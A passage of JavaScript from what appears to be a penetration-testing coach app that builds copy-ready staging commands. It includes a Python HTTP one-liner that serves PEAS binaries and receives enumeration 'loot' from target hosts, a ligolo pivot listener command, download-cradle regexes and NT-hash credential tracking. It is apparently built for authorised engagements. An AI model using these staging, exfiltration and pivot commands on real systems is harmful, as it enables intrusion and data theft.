          stPills += '<button type="button" class="prep-port-pill' + (inBandOn ? ' is-active' : '') + '" data-toggle-card-inband="1" data-target-ip="' + esc(tgtIp) + '" aria-pressed="' + (inBandOn ? 'true' : 'false') + '" title="Zero-network Base64 transfer inside existing shell">In-Band</button>';
          stPills += '</span>';
          var rotPortStr = stMeta && stMeta.rotatedFrom ? String(typeof stMeta.rotatedFrom === "object" ? stMeta.rotatedFrom.port : stMeta.rotatedFrom) : "";
          var stRot = (rotPortStr && httpOn) ? ('<span class="prep-port-rotated">Auto-rotated :' + esc(rotPortStr) + ' -> :' + esc(stagePort) + '</span>') : "";
          var stOwnerNoteHtml = "";
          if (httpOn && typeof OBOL.ports.describePortOwner === "function") {
            var curStFb = stHttp && stHttp.portOwners && stHttp.portOwners[stagePort];
            var curStOwner = OBOL.ports.describePortOwner(activeEng, targetFacts, stagePort, { fallbackOwner: curStFb, currentTarget: tgtIp, servesArsenal: true, forRole: "staging" });
            if (curStOwner && curStOwner.callout) {
              stOwnerNoteHtml = '<div class="prep-port-owner-note" style="margin-top:4px;padding:5px 8px;border-radius:4px;font-size:11px;line-height:1.35;background:rgba(210,153,34,0.12);border:1px solid rgba(210,153,34,0.38);color:#e3b341">' + esc(curStOwner.callout) + '</div>';
            }
          }
          stBarHtml = '<div class="prep-port-bar"><span class="prep-port-lbl">Transfer Mode:</span>' + stPills + stRot + '<button type="button" class="btn-ghost prep-port-drawer-link" data-open-portfw-drawer="1">Ports Drawer</button></div>' + stOwnerNoteHtml;
        }
        steps += stBarHtml;
        var seenHttpServerKeys = {};
        stagedCandidates.forEach(function (st) {
          var stKey = "stage:" + (tgtIp || "host") + ":" + st.key;
          var srvKey = "stage-srv:" + stagePort + ":" + st.key;
          var plan = (OBOL.buildStagePlan && OBOL.buildStagePlan(st, {
            engagement: activeEng,
            facts: targetFacts,
            target: tgtIp,
            wwwdir: wwwdir,
            lhost: lhost,
            port: stagePort,
            tgtIp: tgtIp,
            hasEvilWinrm: effEvilWinrm,
            hasWinrmUploadFail: hasWinrmUploadFail,
            stHttp: stHttp,
            cmdText: activeFilledText
          })) || null;
          if (plan && plan.mode === "http" && isInternalPivotCb && !forwardedPorts[String(plan.port)]) {
            forwardedPorts[String(plan.port)] = true;
            var httpFwdCmd = ['listener_add', '--addr', '0.0.0.0:' + plan.port, '--to', '127.0.0.1:' + plan.port, '--tcp'].join(' ');
            var httpFwdKey = 'ligfwd-http:' + tgtIp + ':' + plan.port;
            var httpFwdDone = !!doneMap[httpFwdKey] || hasActiveLigoloListener(activeEng, plan.port);
            var httpFwdNote = (plan.pivotCallbackIp || pivCbIpHint)
              ? ('Relays HTTP fetches hitting pivot ' + (plan.pivotCallbackIp || pivCbIpHint) + ':' + plan.port + ' back to Kali HTTP server :' + plan.port + '.')
              : ('Relays HTTP staging fetches on :' + plan.port + ' back to Kali :' + plan.port + '.');
            steps += forwardPrepStep(plan.port, 'forward HTTP staging :' + plan.port + ' through pivot', httpFwdCmd, httpFwdNote, httpFwdKey, httpFwdDone);
          }
          if (plan && plan.serverCmd) {
            var httpSrvDedupKey = plan.mode === "http" ? (String(plan.port || "") + "|" + String(plan.wwwDir || "")) : "";
            var skipDupHttpServer = !!(httpSrvDedupKey && seenHttpServerKeys[httpSrvDedupKey]);
            if (httpSrvDedupKey) seenHttpServerKeys[httpSrvDedupKey] = 1;
            if (!skipDupHttpServer) {
              var isPeasReceiver = !!(plan.mode === "http" && action && (action.id === 'windows-enum' || action.id === 'linux-enum'));
              var srvTag = plan.serverTag;
              var srvVar = plan.serverVariant;
              var srvCmd = plan.serverCmd;
              var srvNote = plan.serverNote;
              var hasLiveDualReceiver = Boolean(stHttp && stHttp.activeIsDualReceiver);
              if (isPeasReceiver) {
                var rcvWww = String(plan.wwwDir || wwwdir || '~/.obol/arsenal/www').replace(/\\/g, '/').replace(/"/g, '\\"');
                var rcvSudo = parseInt(plan.port, 10) < 1024 ? 'sudo ' : '';
                var rcvPy = 'mkdir -p loot && ' + rcvSudo + "python3 -c 'import os,re,sys,http.server as h,urllib.parse as u;W=os.path.expanduser(\"" + rcvWww + "\");L=os.path.abspath(\"loot\");W=W if os.path.isdir(W) else L;A=re.compile(r\"\\x1b\\[[0-9;?]*[ -/]*[@-~]\");do_p=lambda s:(fn:=re.sub(r\"[^A-Za-z0-9._-]\",\"_\",os.path.basename(u.parse_qs(u.urlparse(s.path).query).get(\"file\",[\"enum.txt\"])[0]))or\"enum.txt\",d:=s.rfile.read(int(s.headers.get(\"Content-Length\",0))),t:=A.sub(\"\",(d.decode(\"utf-16\")if d[:2]in(b\"\\xff\\xfe\",b\"\\xfe\\xff\")or d[:100].count(0)>15 else d.decode(\"utf-8\",\"replace\")).lstrip(\"\\ufeff\").replace(\"\\x00\",\"\")),p:=os.path.join(L,fn),open(p,\"w\",encoding=\"utf-8\").write(t),print(f\"[+] Saved {p} ({len(t)} chars)\",flush=True),s.send_response(200),s.end_headers(),s.wfile.write(b\"OK\\n\"));H=type(\"H\",(h.SimpleHTTPRequestHandler,),{\"do_POST\":do_p});S=type(\"S\",(h.ThreadingHTTPServer,),{\"handle_error\":lambda s,r,c:None if issubclass(sys.exc_info()[0]or object,(BrokenPipeError,ConnectionResetError))else h.ThreadingHTTPServer.handle_error(s,r,c)});os.chdir(W);print(\"Serving HTTP on 0.0.0.0 port " + plan.port + " ...\",flush=True);S((\"0.0.0.0\"," + plan.port + "),H).serve_forever()'";
                srvCmd = rcvPy;
                srvTag = 'Serve + Receive HTTP';
                srvVar = 'GET ' + (plan.wwwDir || wwwdir) + ' + POST /upload -> loot/ (:' + plan.port + ')';
                srvNote = 'Start once in a Kali tab: serves PEAS binaries on GET and receives pulled logs on POST into loot/ (strips ANSI escapes & UTF-16LE NULs on disk while your terminal keeps live colors).';
                if (plan.reusingActive && !hasLiveDualReceiver) {
                  srvNote += ' If a plain static python3 -m http.server is already running on :' + plan.port + ', stop it first or switch to another port pill above so POST /upload does not return HTTP 501.';
                }
              }
              if (plan.mode === "http" && plan.reusingActive && (!isPeasReceiver || hasLiveDualReceiver)) {
                var openAttr = plan.freshVerified ? "" : " open";
                var ageLabel = plan.freshVerified ? ("Reusing Arsenal HTTP :" + esc(plan.port) + " (verified < 10m ago)") : ("Arsenal HTTP :" + esc(plan.port) + " (> 10m since last verify)");
                steps += '<div class="cmd cmd-prep prep-reuse-http">'
                  + '<div class="cmd-head"><span class="cmd-tag">Arsenal HTTP</span><span class="prep-locus-badge prep-locus-kali">RUN ON KALI</span><span class="cmd-variant">' + ageLabel + '</span></div>'
                  + '<details class="prep-verify-http"' + openAttr + '><summary>Verify :' + esc(plan.port) + ' Server</summary>'
                  + '<div class="cmd-run"><code>' + esc(plan.verifyCmd || srvCmd) + '</code> <button class="btn-copy" data-copy="' + U.attr(plan.verifyCmd || srvCmd) + '" title="Copy verify command">Copy</button></div>'
                  + (isPeasReceiver ? ('<div class="cmd-run" style="margin-top:6px"><code>' + esc(srvCmd) + '</code> <button class="btn-copy" data-copy="' + U.attr(srvCmd) + '" title="Copy dual GET+POST receiver">Copy Receiver</button></div>') : '')
                  + (srvNote ? ('<div class="cmd-note">' + esc(srvNote) + '</div>') : '')
                  + '</details></div>';
              } else {
                var srvDone = !!doneMap[srvKey];
                steps += prepStep(srvTag, srvVar, srvCmd, srvNote, srvKey, srvDone, 'kali');
              }
            }
          }
          if (plan && plan.targetCmd) {
            var inlineAlreadyStages = !!(st && st.file && activeFilledText && (
              new RegExp('(?:DownloadString|DownloadFile|curl(?:\\.exe)?|iwr|Invoke-WebRequest|certutil|wget)\\b[^\\r\\n]*' + String(st.file).replace(/[.*+?^${}()|[\]\\]/g, '\\$&'), 'i').test(activeFilledText)
              || (plan.mode === 'inband' && /(?:FromBase64String|base64\s+-d|OBOL_STAGE_B64)/i.test(activeFilledText))
            ));
            if (inlineAlreadyStages) return;
            var stDone = !!doneMap[stKey];
            if (stDone && latestTgtAct) {
              var latestOut = String(latestTgtAct.stdout || latestTgtAct.output || latestTgtAct.sample || '');
              if (/is not recognized as (?:the name of a cmdlet|an internal or external command)|CommandNotFoundException|No such file or directory/i.test(latestOut)) {
                var latestOutLower = latestOut.toLowerCase();
                var stFileStr = String(st.file || '').toLowerCase();
                var missingOnTargetNow = false;
                if (stFileStr && latestOutLower.indexOf(stFileStr) >= 0) {
                  missingOnTargetNow = true;
                } else {
                  var planBaseMatches = String(plan.targetCmd).match(/[A-Za-z0-9_.-]+\.[A-Za-z0-9]+/g) || [];
                  for (var bi = 0; bi < planBaseMatches.length; bi++) {
                    var candName = planBaseMatches[bi].toLowerCase();
                    if (candName.endsWith('.exe') || candName.endsWith('.ps1') || candName.endsWith('.py') || candName.endsWith('.sh') || candName.endsWith('.bin')) {
                      if (latestOutLower.indexOf(candName) >= 0) {
                        missingOnTargetNow = true;
                        break;
                      }
                    }
                  }
                }
                if (missingOnTargetNow) {
                  stDone = false;
                }
              }
            }
            steps += prepStep(plan.targetTag, plan.targetVariant, plan.targetCmd, plan.targetNote, stKey, stDone, (plan.mode === 'http' || plan.mode === 'inband') ? 'target' : '');
          }
        });
      }
    }
    return steps ? '<div class="move-prep" data-cmd-prep="' + activeIdx + '"><span class="mini-label">Set Up First</span>' + steps + '</div>' : '';
  }

  // ---- pivot staging guide: multi-stage moves (tunnels and pivots) only make sense as a sequence
  //      across TWO machines, and single commands out of context mislead. For these, show an authored
  //      field-notes guide: ordered, machine-labelled, copy-ready, and tickable so you track where you
  //      are in the setup. Authored here (presentation) rather than in the packs, like the Learn field
  //      notes. Gated by move id so it never guesses a machine label it is not sure of. ----
  // The tunnel-setup field notes come from the shared catalog (data/tunnels.js), keyed by move id,
  // so the coach guide and the connectivity-panel chooser never drift.
  function tunnelFor(moveId) { var ts = OBOL.TUNNELS || []; for (var i = 0; i < ts.length; i++) if (ts[i].moveId === moveId) return ts[i]; return null; }
  // The step list itself is rendered by the shared OBOL.renderTunnelSteps (data/tunnels.js), so the
  // coach's Setup guide and the hub's tunnel chooser can never drift. Here we only wrap it in the
  // collapsible <details> and add the when / before-you-start intro.
  function stagingGuide(action, params) {
    var s = tunnelFor(action.id); if (!s || !OBOL.renderTunnelSteps) return '';
    var intro = (s.when || s.summary ? '<p class="stage-intro">' + esc(s.when || s.summary) + '</p>' : '')
      + (s.prereq ? '<p class="stage-prereq"><span class="stage-prereq-l">Before You Start:</span> ' + esc(s.prereq) + '</p>' : '');
    return '<details class="move-staging"><summary><span class="stage-sum-l">Setup Guide</span>'
      + '<span class="stage-sum-d">Step by step, on your box and the host</span></summary>'
      + intro + OBOL.renderTunnelSteps(s, params) + '</details>';
  }

  // ===================================================================================================
  // Next Steps redesign - a ranked card grid (left) + a field-notes canvas (right). Cards are compact and
  // scannable; selecting one morphs it wider, reveals its commands with a Remote/On-Host toggle, and loads
  // the field notes for the selected command into the canvas. Glow follows selection; #1 keeps a persistent
  // "Suggested Start" tag. See docs/mockups/next-steps-redesign.html for the agreed design.
  // ===================================================================================================

  // Which card is open, which command inside it, which locus tab. Module-level so it survives the route's
  // full re-renders (a fact change re-renders the whole coach); validated against the live set each render.
  var nsSel = { id: null, idx: 0, locus: null, userLocus: false, userCmd: false, batchSelected: false, individualCredFocus: null, individualCredTarget: null };
  var _autoFocusSwitchNotice = null;
  var _manualPillarMoveId = null;
  // Multi-open (owner-requested, default OFF): when on, clicking a card toggles it and leaves the others
  // open, so you can read several side by side; nsSel stays the FOCUSED card that drives the field-notes
  // canvas. nsOpen is the set of expanded card ids (it always contains nsSel.id). The default single-focus
  // behaviour is unchanged. The preference persists per engagement in eng.ui.nsMultiOpen.
  var nsOpen = {};
  function nsMultiOpen() { try { return !!(((OBOL.store.active() || {}).ui || {}).nsMultiOpen); } catch (e) { return false; } }
  function nsFocusMode() { try { return !!(((OBOL.store.active() || {}).ui || {}).nsFocusMode); } catch (e) { return false; } }
  var NS_INFRA = { 'target.configured': 1, 'host.up': 1, 'ports.open': 1, 'scan.nmap.quick': 1 };

  // Inline formatting for an authored note line: a `backtick` span renders as a monospace, click-to-copy
  // <code> chip, so an error string reads as code and a fix command lifts in one click. Everything outside
  // the backticks is escaped as plain text; the chip carries the RAW text in data-copy for an exact copy.
  function fmtNote(s) {
    s = String(s == null ? '' : s);
    var out = '', re = /`([^`]+)`/g, last = 0, m;
    while ((m = re.exec(s)) !== null) {
      out += esc(s.slice(last, m.index));
      out += '<code class="ns-ic" data-copy="' + U.attr(m[1]) + '" title="Click to copy">' + esc(m[1]) + '</code>';
      last = m.index + m[0].length;
    }
    return out + esc(s.slice(last));
  }

  // Tokens that come from an EARNED fact (you discover them on the box): the domain, the base DN, a
  // credential, a captured hash, the scanned ports. These GATE a command, because until the fact is proven
  // the command cannot run. Operator config (target, lhost, lport, wordlist) is deliberately NOT here: the
  // user sets those, so a command that only needs config still shows with its fill box.
  var GATE_TOKENS = (OBOL.command && OBOL.command.EARNED_TOKENS) || { domain: 1, basedn: 1, dc: 1, dc_netbios: 1, dc_account: 1, user: 1, password: 1,
    nthash: 1, userlist: 1, hashfile: 1, domain_sid: 1, target_sam: 1, group: 1, abuse_groups_quoted: 1, ca_name: 1, template: 1,
    pfx: 1, nmap_ports: 1, krbtgt_hash: 1, dahash: 1, dauser: 1, flag_path_local: 1, flag_smb_path_local: 1, flag_path_root: 1, share: 1, cpassword: 1 };
  // Human phrasing for the "unlocks once you have ..." affordance (deduped). user/password both read as
  // "a credential" so a command needing both reads once.
  var GATE_LABEL = { domain: 'the domain', basedn: 'the base DN', dc: 'the DC', dc_netbios: 'the DC name',
    dc_account: 'the DC account', user: 'a credential', password: 'a credential', nthash: 'an NT hash',
    userlist: 'a user list', hashfile: 'a captured hash', domain_sid: 'the domain SID', user_sid: 'the user SID', group: 'a group',
    abuse_groups_quoted: 'a writable group',
    ca_name: 'the CA name', template: 'a cert template', pfx: 'a certificate', nmap_ports: 'a port scan',
    krbtgt_hash: 'the krbtgt hash', target_sam: 'the SAM', flag_path_local: 'the located user flag',
    flag_smb_path_local: 'the located user flag',
    flag_path_root: 'the located root flag', share: 'a readable share', cpassword: 'a GPP cpassword',
    masterkey_file: 'a DPAPI masterkey file', credential_blob: 'a DPAPI credential blob', blob: 'a DPAPI credential blob' };
  // A command is GATED when, after filling from the engagement's facts/params, it still carries an unfilled
  // EARNED token: a value meant to come from a proven fact the operator has not earned yet. Its time has not
  // come, so the coach hides it rather than showing a dead "Needs: basedn" line, and it reappears, filled,
  // the moment the fact that feeds it is proven.
  function cmdUnmetGates(v) {
    return OBOL.command.unfilledTokens((v && v.filled) || '').filter(function (t) { return GATE_TOKENS[t]; });
  }
  function cmdGated(v) { return !!(v && v.blocked) || cmdUnmetGates(v).length > 0; }

  function cmdWasTriedInEpoch(move, cmdObj, filledObj, eng, curEpoch, target, context) {
    if (!move || !cmdObj || !eng) return false;
    var filledStr = filledObj && filledObj.filled ? filledObj.filled : '';
    var cmdExecLoc = (OBOL.pack && OBOL.pack.commandExecutionLocus) ? OBOL.pack.commandExecutionLocus(cmdObj) : '';
    var ctxAligned = (context && cmdExecLoc && context.locus && context.locus !== cmdExecLoc)
      ? Object.assign({}, context, { locus: cmdExecLoc })
      : context;
    if (OBOL.command && OBOL.command.commandTriedInEpoch) {
      return OBOL.command.commandTriedInEpoch(move, cmdObj, filledStr, eng.activities || [], curEpoch, target || move.contextTarget || (eng.params && eng.params.target), ctxAligned);
    }
    return false;
  }

  var SWEEP_MOVES = {
    'nmap-fast-open-ports': 1,
    'nmap-version-scripts': 1,
    'nmap-vuln-scripts': 1,
    'nmap-udp-top': 1,
    'validate-credential': 1,
    'recon-smb-anon': 1,
    'ad-dc-identify': 1
  };

  function _normBareUser(u) {
    var s = String(u || '').trim().toLowerCase();
    if (!s) return '';
    return s.replace(/^.*\\/, '').split('@')[0].trim();
  }

  function _hostOpenPorts(eng, ip) {
    var ports = [], seen = {};
    var scope = 'host:' + ip;
    ((eng && eng.facts) || []).forEach(function (f) {
      if (!f || f.state === 'refuted' || f.scope !== scope) return;
      var m = /^port:(\d+)$/.exec(String(f.kind || ''));
      if (m) {
        var pn = parseInt(m[1], 10);
        if (!isNaN(pn) && !seen[pn]) { seen[pn] = 1; ports.push(pn); }
      }
    });
    ports.sort(function (a, b) { return a - b; });
    return ports;
  }

  function _hasEstablishedPivotTunnel(eng, ipOpt) {
    if (!eng) return false;
    var hasFactTunnel = !!(Array.isArray(eng.facts) && eng.facts.some(function (f) {
      if (!f || f.state !== 'supported') return false;
      var v = f.value || {};
      if (f.kind === 'tunnel.socks') return true;
      if (f.kind === 'tunnel.route') {
        if (v.via === 'ligolo' && f.scope && f.scope.indexOf('host:') === 0) {
          var pivScopeIp = f.scope.slice(5);
          if (OBOL.pack && OBOL.pack.ligoloAwaitingKernelRoute && OBOL.pack.ligoloAwaitingKernelRoute(null, eng, pivScopeIp)) {
            return false;
          }
        }
        return true;
      }
      if (f.kind === 'pivot.tunnel.active') {
        if (v.type === 'chisel' || v.type === 'ssh-dynamic' || v.type === 'sshuttle') return true;
        if (v.type === 'ligolo') {
          if (v.pivot && OBOL.pack && OBOL.pack.ligoloAwaitingKernelRoute && OBOL.pack.ligoloAwaitingKernelRoute(null, eng, v.pivot)) {
            return false;
          }
          return true;
        }
      }
      return false;
    }));
    if (hasFactTunnel) return true;
    if (ipOpt && OBOL.store && typeof OBOL.store.pivotRouteForTarget === 'function') {
      var piv = OBOL.store.pivotRouteForTarget(ipOpt);
      if (piv && piv.active && (piv.tunnelKind === 'route' || piv.tunnelKind === 'socks')) {
        if (piv.via === 'ligolo' && piv.pivotHost && OBOL.pack && OBOL.pack.ligoloAwaitingKernelRoute && OBOL.pack.ligoloAwaitingKernelRoute(null, eng, piv.pivotHost)) {
          return false;
        }
        return true;
      }
    }
    return false;
  }

  function _hostHasPortScan(eng, ip, openPorts) {
    if (openPorts && openPorts.length > 0) return true;
    if (eng && !eng._nmapZeroPortBackfilled && OBOL.store && OBOL.store.factSetForTarget) {
      try { OBOL.store.factSetForTarget(ip); } catch (_e) {}
    }
    var scope = 'host:' + ip;
    var hasScan = false, onlyZeroPortQuick = true;
    ((eng && eng.facts) || []).forEach(function (f) {
      if (!f || f.state !== 'supported' || f.scope !== scope) return;
      if (f.kind === 'ports.open' || f.kind === 'scan.nmap.full') {
        hasScan = true;
        onlyZeroPortQuick = false;
      } else if (f.kind === 'scan.nmap.quick') {
        hasScan = true;
        if (!f.value || f.value.noOpenPorts !== true || /proxychains/i.test(String(f.source || ''))) {
          onlyZeroPortQuick = false;
        }
      }
    });
    if (!hasScan) return false;
    if (onlyZeroPortQuick && _hasEstablishedPivotTunnel(eng, ip)) {
      return false;
    }
    return true;
  }

  function _externalSubnetPrefixes16(eng) {
    var tgts = ((eng && eng.targets) || []).filter(function (t) { return t && (t.ip || t.id); });
    if (tgts.length < 2) return {};
    var pfxCounts = {}, pfxWithPorts = {}, pfxWithBriefingCred = {};
    var distinct = [];
    tgts.forEach(function (t) {
      var ip = String(t.ip || t.id || '').trim();
      var p16 = (/^(\d{1,3}\.\d{1,3})\./.exec(ip) || [])[1] || '';
      if (!p16) return;
      if (!pfxCounts[p16]) distinct.push(p16);
      pfxCounts[p16] = (pfxCounts[p16] || 0) + 1;
      if (_hostOpenPorts(eng, ip).length > 0) pfxWithPorts[p16] = true;
    });
    if (distinct.length < 2) return {};
    if (Object.keys(pfxWithPorts).length > 0) return pfxWithPorts;
    var p = (eng && eng.params) || {};
    var lhostP16 = (/^(\d{1,3}\.\d{1,3})\./.exec(String(p.lhost || '').trim()) || [])[1] || '';
    if (lhostP16 && pfxCounts[lhostP16]) {
      var resL = {};
      resL[lhostP16] = true;
      return resL;
    }
    ((eng && eng.facts) || []).forEach(function (f) {
      if (!f || f.state !== 'supported' || f.kind !== 'credential.available') return;
      var v = f.value || {};
      var fh = String(v.forHost || v.originHost || (/^host:/.test(f.scope || '') && f.scope !== 'host:target' ? f.scope.slice(5) : '') || '').trim();
      var fp16 = (/^(\d{1,3}\.\d{1,3})\./.exec(fh) || [])[1] || '';
      if (fp16 && pfxCounts[fp16]) pfxWithBriefingCred[fp16] = true;
    });
    if (Object.keys(pfxWithBriefingCred).length > 0) return pfxWithBriefingCred;
    var paramTgtP16 = (/^(\d{1,3}\.\d{1,3})\./.exec(String(p.target || '').trim()) || [])[1] || '';
    if (paramTgtP16 && pfxCounts[paramTgtP16]) {
      var resT = {};
      resT[paramTgtP16] = true;
      return resT;
    }
    var bestP16 = distinct[0], bestCnt = pfxCounts[bestP16] || 0;
    for (var di = 1; di < distinct.length; di++) {
      var candP = distinct[di];
      if ((pfxCounts[candP] || 0) > bestCnt) {
        bestP16 = candP;
        bestCnt = pfxCounts[candP];
      }
    }
    var resM = {};
    resM[bestP16] = true;
    return resM;
  }

  function _isUnreachedPivotHost(eng, ip) {
    if (!eng || !ip) return false;
    if (OBOL.pack && typeof OBOL.pack.isUnreachedPivotHost === 'function') {
      return OBOL.pack.isUnreachedPivotHost(eng, ip);
    }
    var openPorts = _hostOpenPorts(eng, ip);
    if (openPorts && openPorts.length > 0) return false;
    if (_hasEstablishedPivotTunnel(eng, ip)) return false;
    var ipPfx16 = (/^(\d{1,3}\.\d{1,3})\./.exec(String(ip).trim()) || [])[1] || '';
    if (!ipPfx16) return false;
    var extPfxs = _externalSubnetPrefixes16(eng);
    if (!extPfxs || !Object.keys(extPfxs).length) return false;
    return !extPfxs[ipPfx16];
  }

  var _hcsCacheEng = null;
  var _hcsCacheStamp = '';
  var _hcsCacheMap = {};
  var _hcsCredsList = null;

  function _getHcsCache(eng) {
    if (!eng) return null;
    var facts = eng.facts || [];
    var acts = eng.activities || [];
    var fHash = facts.length;
    for (var i = 0; i < facts.length; i++) {
      var f = facts[i];
      if (f) fHash = ((fHash << 5) - fHash + (f.state ? f.state.charCodeAt(0) : 0) + (f.kind ? f.kind.length : 0)) | 0;
    }
    var firstA = acts.length ? acts[0] : null;
    var stamp = (eng._rev || 0) + '|' + facts.length + '|' + fHash + '|' + acts.length + '|' + (firstA ? (firstA.at || '') + ':' + (firstA.command || '').length : '');
    if (_hcsCacheEng !== eng || _hcsCacheStamp !== stamp) {
      _hcsCacheEng = eng;
      _hcsCacheStamp = stamp;
      _hcsCacheMap = {};
      _hcsCredsList = null;
    }
    return _hcsCacheMap;
  }

  function _cachedCredentials(eng) {
    if (!eng || !OBOL.context || !OBOL.context.credentials) return [];
    _getHcsCache(eng);
    if (!_hcsCredsList) _hcsCredsList = OBOL.context.credentials(eng) || [];
    return _hcsCredsList;
  }

  function _credMatchesForHost(eng, ip, credObj) {
    if (!credObj || !credObj.forHost || !ip) return false;
    var fh = String(credObj.forHost).trim().toLowerCase();
    if (!fh) return false;
    var ipLow = String(ip).trim().toLowerCase();
    if (fh === ipLow || fh === ('host:' + ipLow)) return true;
    var shortFh = fh.split('.')[0];
    var targets = (eng && Array.isArray(eng.targets)) ? eng.targets : [];
    for (var ti = 0; ti < targets.length; ti++) {
      var t = targets[ti];
      if (!t || String(t.ip || t.id || '').toLowerCase() !== ipLow) continue;
      var hNames = [t.hostname, t.label, t.fqdn, t.name];
      for (var hi = 0; hi < hNames.length; hi++) {
        var hn = String(hNames[hi] || '').trim().toLowerCase();
        if (hn && (hn === fh || hn.split('.')[0] === shortFh)) return true;
      }
    }
    var facts = (eng && Array.isArray(eng.facts)) ? eng.facts : [];
    var scope = 'host:' + ip;
    for (var fi = 0; fi < facts.length; fi++) {
      var f = facts[fi];
      if (!f || f.state !== 'supported' || f.scope !== scope || !f.value) continue;
      if (f.kind === 'host.Identity' || f.kind === 'host.hostname' || f.kind === 'smb.Workgroup' || f.kind === 'ad.dc_candidate') {
        var cands = [f.value.hostname, f.value.netbios, f.value.fqdn, f.value.computer, f.value.name];
        for (var ci = 0; ci < cands.length; ci++) {
          var cn = String(cands[ci] || '').trim().toLowerCase();
          if (cn && (cn === fh || cn.split('.')[0] === shortFh)) return true;
        }
      }
    }
    return false;
  }

  function _findSshPort(eng, ip, openPorts) {
    if (!openPorts || !openPorts.length) return 0;
    if (openPorts.indexOf(22) >= 0) return 22;
    if (openPorts.indexOf(2222) >= 0) return 2222;
    var facts = (eng && eng.facts) || [];
    var scope = 'host:' + ip;
    for (var i = 0; i < facts.length; i++) {
      var f = facts[i];
      if (!f || f.state !== 'supported' || f.scope !== scope) continue;
      var m = /^port:(\d+)$/.exec(f.kind || '');
      if (m && f.value && /^ssh/i.test(String(f.value.service || ''))) return parseInt(m[1], 10);
    }
    return 0;
  }

  function _hostCredStatus(eng, ip, userBare, credId, credObj) {
    var cache = _getHcsCache(eng);
    var cacheKey = ip + '|' + (userBare || '') + '|' + (credId || '') + '|' + (credObj ? (credObj.id || '') + ':' + (credObj.password || '') + ':' + (credObj.nthash || '') + ':' + (credObj.forHost || '') + ':' + (credObj.accountType || '') + ':' + (credObj.domain || '') + ':' + (credObj.vaultUnlockOnly ? '1' : '0') : '');
    if (cache && cache[cacheKey]) return cache[cacheKey];
    var scope = 'host:' + ip;
    var facts = (eng && eng.facts) || [];
    var hasAdmin = false, hasExecutableAdmin = false, sawUacFilteredAdmin = false, sawUnfilteredAdmin = false;
    var hasValid = false, hasDenied = false, hostOwned = false;
    var protoAuthed = {}, protoDenied = {}, protoTested = {};
    if (!credObj && credId && eng) {
      var allC = _cachedCredentials(eng);
      for (var ci0 = 0; ci0 < allC.length; ci0++) {
        var candC = allC[ci0];
        if (candC && (candC.id === credId || (Array.isArray(candC.altIds) && candC.altIds.indexOf(credId) >= 0))) {
          credObj = candC;
          break;
        }
      }
    }
    var uMatch = _normBareUser((credObj && credObj.user) || userBare || '');
    if (userBare !== '__probe__' && _isSkippedSweepCred(credObj, uMatch)) {
      var skipRes = { state: 'unreachable', badge: (credObj && credObj.vaultUnlockOnly) ? 'Vault key' : 'Skipped', tone: 'untested', needsSweep: false, untestedProtocols: [] };
      if (cache) cache[cacheKey] = skipRes;
      return skipRes;
    }
    var credPw = credObj ? String(credObj.password || '').trim() : '';
    var credNt = (OBOL.facts && OBOL.facts.normNtHash)
      ? OBOL.facts.normNtHash(credObj && credObj.nthash)
      : (credObj ? String(credObj.nthash || '').trim().toLowerCase() : '');
    if (credNt === '31d6cfe0d16ae931b73c59d7e0c089c0') credNt = '';
    var credEffNt = (OBOL.facts && OBOL.facts.effectiveNtHash && credObj)
      ? OBOL.facts.effectiveNtHash(credObj)
      : (credPw ? _ntHashFromCleartext(credPw) : credNt);
    if (credEffNt === '31d6cfe0d16ae931b73c59d7e0c089c0') credEffNt = '';
    var credFp = credObj ? (credObj.credentialFingerprint || '') : '';
    var altIds = (credObj && Array.isArray(credObj.altIds)) ? credObj.altIds : [];
    var altFps = (credObj && Array.isArray(credObj.altFingerprints)) ? credObj.altFingerprints : [];
    var equivIds = {};
    var equivFps = {};
    var equivSecFps = {};
    var equivTokens = [];
    function _addHcsTok(tok) {
      var tl = String(tok || '').trim().toLowerCase();
      if (tl && equivTokens.indexOf(tl) < 0) equivTokens.push(tl);
    }
    if (credId) equivIds[credId] = 1;
    if (credObj && credObj.id) equivIds[credObj.id] = 1;
    altIds.forEach(function (aid) { if (aid) equivIds[aid] = 1; });
    if (credFp) equivFps[credFp] = 1;
    altFps.forEach(function (afp) { if (afp) equivFps[afp] = 1; });
    if (credPw) _addHcsTok(credPw);
    if (credNt) _addHcsTok(credNt);
    if (credEffNt) _addHcsTok(credEffNt);
    if (OBOL.facts && OBOL.facts.fingerprint) {
      if (credPw) {
        equivSecFps[OBOL.facts.fingerprint('pw:' + credPw)] = 1;
        if (credObj && credObj.password && String(credObj.password) !== credPw) equivSecFps[OBOL.facts.fingerprint('pw:' + String(credObj.password))] = 1;
      }
      if (credNt) {
        equivSecFps[OBOL.facts.fingerprint('nt:' + credNt)] = 1;
        equivSecFps[OBOL.facts.fingerprint('pw:' + credNt)] = 1;
      }
      if (credEffNt) {
        equivSecFps[OBOL.facts.fingerprint('nt:' + credEffNt)] = 1;
        equivSecFps[OBOL.facts.fingerprint('pw:' + credEffNt)] = 1;
      }
    }
    if (eng && credEffNt && uMatch && uMatch !== '__probe__') {
      var allSibs = _cachedCredentials(eng);
      for (var si0 = 0; si0 < allSibs.length; si0++) {
        var sc0 = allSibs[si0];
        if (!sc0 || !sc0.user) continue;
        if (_normBareUser(sc0.user) !== uMatch) continue;
        var scEff = (OBOL.facts && OBOL.facts.effectiveNtHash) ? OBOL.facts.effectiveNtHash(sc0) : '';
        if (!scEff || scEff !== credEffNt) continue;
        if (sc0.id) equivIds[sc0.id] = 1;
        if (Array.isArray(sc0.altIds)) sc0.altIds.forEach(function (ai2) { if (ai2) equivIds[ai2] = 1; });
        if (sc0.credentialFingerprint) equivFps[sc0.credentialFingerprint] = 1;
        if (Array.isArray(sc0.altFingerprints)) sc0.altFingerprints.forEach(function (af2) { if (af2) equivFps[af2] = 1; });
        var scPw = String(sc0.password || '').trim();
        var scNt = (OBOL.facts && OBOL.facts.normNtHash) ? OBOL.facts.normNtHash(sc0.nthash) : String(sc0.nthash || '').trim().toLowerCase();
        if (scPw) {
          _addHcsTok(scPw);
          if (OBOL.facts && OBOL.facts.fingerprint) {
            equivSecFps[OBOL.facts.fingerprint('pw:' + scPw)] = 1;
            if (sc0.password && String(sc0.password) !== scPw) equivSecFps[OBOL.facts.fingerprint('pw:' + String(sc0.password))] = 1;
          }
        }
        if (scNt) {
          _addHcsTok(scNt);
          if (OBOL.facts && OBOL.facts.fingerprint) {
            equivSecFps[OBOL.facts.fingerprint('nt:' + scNt)] = 1;
            equivSecFps[OBOL.facts.fingerprint('pw:' + scNt)] = 1;
          }
        }
      }
      if (Array.isArray(eng.activities) && OBOL.facts && OBOL.facts.ntHashFromCleartext) {
